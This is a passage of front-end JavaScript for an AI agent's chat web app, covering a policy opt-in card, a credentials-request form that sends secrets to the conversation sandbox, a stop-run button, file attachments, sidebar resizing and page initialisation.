    noJoin.textContent = 'opt in without joining channel';
    const view = document.createElement('a');
    view.className = 'policy-view';
    view.href = safeUrl(ev.url) || '#';
    view.target = '_blank';
    view.rel = 'noopener noreferrer';
    view.textContent = 'Read the policy in Slack';
    const status = document.createElement('p');
    status.className = 'policy-status';
    status.setAttribute('role', 'status');
    actions.append(join, noJoin, view);
    card.append(text, actions, status);
    turn.querySelector('.turn-content').appendChild(card);
    if (policyConsented) markPolicyDone(card);

    const optIn = async (joinChannel) => {
      join.disabled = noJoin.disabled = true;
      status.textContent = 'Opting in…';
      try {
        await apiJson('/api/settings/policy', {
          method: 'POST',
          headers: { 'Content-Type': 'application/json' },
          body: JSON.stringify({ opt_in: true, join_channel: joinChannel }),
        });
        setPolicyConsented(true);
      } catch (err) {
        console.error('Opt-in failed', err);
        join.disabled = noJoin.disabled = false;
        status.textContent = "Couldn't opt you in. Try again.";
      }
    };
    join.addEventListener('click', () => optIn(true));
    noJoin.addEventListener('click', () => optIn(false));
  }

  // --- a credentials request (agent.credentials_request): the values go straight to the
  // server, which puts them in the sandbox; they're never in the conversation's log ------

  function renderCredentialsRequest(ev) {
    const turn = ensureTurn();
    const card = el('form', 'policy-card credentials-card');
    card.dataset.requestId = ev.request_id || '';
    card.appendChild(el('p', 'credentials-title', 'Coolton has requested the following credentials:'));
    if (ev.reason) card.appendChild(el('p', 'credentials-reason', ev.reason));
    const inputs = [];
    (ev.credentials || []).forEach((c) => {
      const row = el('label', 'credentials-field');
      const name = el('code', 'credentials-name', c.name || '');
      const input = document.createElement('input');
      input.type = 'password';
      input.autocomplete = 'off';
      input.spellcheck = false;
      input.maxLength = 3000;
      input.className = 'credentials-input';
      input.dataset.name = c.name || '';
      input.placeholder = 'leave empty to decline';
      row.appendChild(name);
      if (c.description) row.appendChild(el('span', 'credentials-desc', c.description));
      row.appendChild(input);
      card.appendChild(row);
      inputs.push(input);
    });
    card.appendChild(el('p', 'credentials-note',
      "What you enter goes straight into this conversation's sandbox: coolton's AI never sees the values."));
    const actions = el('div', 'policy-actions');
    const save = el('button', 'btn btn-primary', 'Save credentials');
    save.type = 'submit';
    const decline = el('button', 'btn', 'Decline all');
    decline.type = 'button';
    actions.append(save, decline);
    const status = el('p', 'policy-status');
    status.setAttribute('role', 'status');
    card.append(actions, status);
    turn.querySelector('.turn-content').appendChild(card);

    const send = async (payload, busyText) => {
      save.disabled = decline.disabled = true;
      inputs.forEach((i) => { i.disabled = true; });
      status.textContent = busyText;
      try {
        const resp = await api(`/api/conversations/${encodeURIComponent(currentConversationId)}` +
          `/credentials/${encodeURIComponent(card.dataset.requestId)}`, {
          method: 'POST',
          headers: { 'Content-Type': 'application/json' },
          body: JSON.stringify(payload),
        });
        if (resp.status === 409) {
          finishCredentials(card, 'This request has already ended.');
          return;
        }
        if (!resp.ok) {
          const detail = await resp.json().catch(() => ({}));
          throw new Error(detail.detail || `HTTP ${resp.status}`);
        }
        inputs.forEach((i) => { i.value = ''; });
      } catch (err) {
        console.error('Credentials request failed', err);
        save.disabled = decline.disabled = false;
        inputs.forEach((i) => { i.disabled = false; });
        status.textContent = `Not saved: ${err.message}. Try again.`;
      }
    };
    card.addEventListener('submit', (e) => {
      e.preventDefault();
      const values = {};
      inputs.forEach((i) => { if (i.value.trim()) values[i.dataset.name] = i.value; });
      send({ values }, 'Saving…');
    });
    decline.addEventListener('click', () => send({ decline: true }, 'Declining…'));
  }

  function finishCredentials(card, text) {
    card.classList.add('done');
    card.querySelectorAll('input').forEach((i) => { i.value = ''; });
    card.querySelectorAll('button, input').forEach((n) => { n.disabled = true; });
    card.querySelector('.policy-status').textContent = text;
  }

  function markCredentialsAnswered(ev) {
    const card = [...transcriptEl.querySelectorAll('.credentials-card')]
      .find((c) => c.dataset.requestId === ev.request_id);
    if (!card) return;
    const names = (list) => (list || []).join(', ');
    let text;
    if (ev.withdrawn) text = 'No answer in time, so coolton withdrew the request.';
    else if ((ev.provided || []).length) {
      text = `Saved ${names(ev.provided)} for coolton.` + ((ev.declined || []).length ? ` Declined ${names(ev.declined)}.` : '');
    } else text = 'You declined the request.';
    finishCredentials(card, text);
  }

  function markPolicyDone(card) {
    card.classList.add('done');
    card.querySelectorAll('.policy-actions button').forEach((b) => { b.disabled = true; });
    card.querySelector('.policy-status').textContent =
      "You're opted in. Send your message again and coolton will answer it.";
  }

  function setPolicyConsented(value) {
    policyConsented = value;
    if (value) transcriptEl.querySelectorAll('.policy-card:not(.done)').forEach(markPolicyDone);
  }

  stopBtn.addEventListener('click', async () => {
    if (!currentConversationId || isStopping) return;
    // Say so immediately: the halt lands at coolton's next checkpoint, which can
    // be a second or two into a long tool call.
    isStopping = true;
    updateComposerState();
    updateStatusBar();
    try {
      await api(`/api/conversations/${currentConversationId}/stop`, { method: 'POST' });
    } catch (err) {
      console.error('Failed to stop the run', err);
      isStopping = false;
      updateComposerState();
      updateStatusBar();
    }
  });

  attachBtn.addEventListener('click', () => fileInput.click());
  fileInput.addEventListener('change', async () => {
    for (const file of fileInput.files) await uploadAttachment(file);
    fileInput.value = '';
  });

  composerEl.addEventListener('dragover', (e) => e.preventDefault());
  composerEl.addEventListener('drop', async (e) => {
    e.preventDefault();
    for (const file of e.dataTransfer.files) await uploadAttachment(file);
  });

  async function uploadAttachment(file) {
    if (!currentConversationId) await createConversation();
    if (!currentConversationId) return;
    const chip = document.createElement('div');
    chip.className = 'attachment-chip';
    chip.textContent = `Uploading ${file.name}…`;
    attachmentTray.hidden = false;
    attachmentTray.appendChild(chip);
    try {
      const form = new FormData();
      form.append('file', file);
      const resp = await api(`/api/conversations/${currentConversationId}/attachments`, { method: 'POST', body: form });
      if (!resp.ok) throw new Error(`upload failed: ${resp.status}`);
      const meta = await resp.json();
      meta.media_type = file.type;
      pendingAttachments.push(meta);
      renderAttachmentTray();
    } catch (err) {
      console.error('Attachment upload failed', err);
      chip.remove();
      if (!attachmentTray.children.length) attachmentTray.hidden = true;
    }
  }

  function renderAttachmentTray() {
    attachmentTray.innerHTML = '';
    if (!pendingAttachments.length) { attachmentTray.hidden = true; return; }
    attachmentTray.hidden = false;
    for (const a of pendingAttachments) {
      const chip = renderAttachmentChip(a);
      const remove = document.createElement('button');
      remove.type = 'button';
      remove.className = 'remove-attachment';
      remove.textContent = '×';
      remove.title = `Remove ${a.name || 'attachment'}`;
      remove.addEventListener('click', () => {
        pendingAttachments = pendingAttachments.filter((x) => x.id !== a.id);
        renderAttachmentTray();
      });
      chip.appendChild(remove);
      attachmentTray.appendChild(chip);
    }
  }

  // ---------------------------------------------------------------------
  // Drawer (mobile)
  // ---------------------------------------------------------------------

  function closeDrawer() { appEl.classList.remove('drawer-open'); }
  drawerToggle.addEventListener('click', () => appEl.classList.toggle('drawer-open'));
  backdrop.addEventListener('click', closeDrawer);

  // ---------------------------------------------------------------------
  // Init
  // ---------------------------------------------------------------------

  // Doesn't create anything — see showDraftState's own comment. Only the
  // composer's first send (createConversation, below) actually POSTs one.
  newConvoBtn.addEventListener('click', () => {
    showDraftState();
    closeDrawer();
    editor.focus(true);
  });

  // ---------------------------------------------------------------------
  // Resizing the sidebar (drag its edge; arrow keys on the handle; double-click resets)
  // ---------------------------------------------------------------------

  const SIDEBAR_KEY = 'coolton.sidebarWidth';
  const SIDEBAR_DEFAULT = 252;
  const sidebarResizer = $('sidebarResizer');

  function clampSidebar(w) {
    return Math.round(Math.max(200, Math.min(w, Math.min(520, window.innerWidth - 380))));
  }

  function setSidebarWidth(w, persist) {
    const width = clampSidebar(w);
    document.documentElement.style.setProperty('--sidebar-w', `${width}px`);
    sidebarResizer.setAttribute('aria-valuenow', String(width));
    if (persist) { try { localStorage.setItem(SIDEBAR_KEY, String(width)); } catch (e) { /* ignore */ } }
    return width;
  }

  try {
    const saved = parseInt(localStorage.getItem(SIDEBAR_KEY) || '', 10);
    if (saved) setSidebarWidth(saved, false);
  } catch (e) { /* ignore */ }

  sidebarResizer.addEventListener('pointerdown', (e) => {
    if (e.button !== 0) return;
    e.preventDefault();
    sidebarResizer.setPointerCapture(e.pointerId);
    document.body.classList.add('resizing-sidebar');
    const left = $('sidebar').getBoundingClientRect().left;
    const move = (ev) => setSidebarWidth(ev.clientX - left, false);
    const up = (ev) => {
      setSidebarWidth(ev.clientX - left, true);
      document.body.classList.remove('resizing-sidebar');
      sidebarResizer.removeEventListener('pointermove', move);
      sidebarResizer.removeEventListener('pointerup', up);
      sidebarResizer.removeEventListener('pointercancel', up);
    };
    sidebarResizer.addEventListener('pointermove', move);
    sidebarResizer.addEventListener('pointerup', up);
    sidebarResizer.addEventListener('pointercancel', up);
  });
  sidebarResizer.addEventListener('dblclick', () => setSidebarWidth(SIDEBAR_DEFAULT, true));
  sidebarResizer.addEventListener('keydown', (e) => {
    const current = $('sidebar').getBoundingClientRect().width;
    if (e.key === 'ArrowLeft') { e.preventDefault(); setSidebarWidth(current - 16, true); }
    if (e.key === 'ArrowRight') { e.preventDefault(); setSidebarWidth(current + 16, true); }
  });
  window.addEventListener('resize', () => {
    const current = $('sidebar').getBoundingClientRect().width;
    if (window.innerWidth > 900 && clampSidebar(current) !== Math.round(current)) setSidebarWidth(current, false);
  });

  window.addEventListener('popstate', async () => {
    const id = new URLSearchParams(location.search).get('c');
    if (id) {
      if (id === currentConversationId) return;
      try {
        await selectConversation(id, { skipHistory: true });
      } catch (err) {
        console.error('Failed to open conversation from history', err);
        showDraftState({ skipHistory: true });
      }
    } else if (currentConversationId) {
      showDraftState({ skipHistory: true });
    }
  });

  async function init() {
    const params = new URLSearchParams(location.search);
    if (params.has('signed_out') || params.has('auth_error')) {
      // Bail before any authenticated call (api()'s own 401 handler would
      // otherwise bounce straight back through /oauth/login itself).
      history.replaceState(null, '', location.pathname);
      renderAuthScreen(
        params.has('signed_out') ? "You're signed out." : "Sign-in didn't go through. Try again."
      );
      return;
    }
    window.CooltonSettings.init({
      apiJson,
      getMe: () => me,
      onPolicyChange: (value) => {
        setPolicyConsented(value);
        if (me) me.policy_consent = value;
      },
      onTraceStyle: (value) => {
        if (me) me.trace_style = value;
        setTraceStyle(value);
      },
    });
    try {
      await emojiMapReady;
      await loadMe();
      // "/" on its own (no ?c=) is the same starting point as New session,
      // not a jump into whichever conversation was updated most recently —
      // only a URL that actually names one opens it.
      await loadConversations(params.get('c') || undefined, { skipHistory: true });
    } catch (err) {
      console.error('Failed to initialize coolton web UI', err);
    }
    // Only the currently-open conversation has a live stream, so a turn
    // finishing in another one is otherwise invisible until this polls it.
    setInterval(() => {
      if (!document.hidden) refreshSidebarMeta();
    }, 10000);
  }
  init();
})();
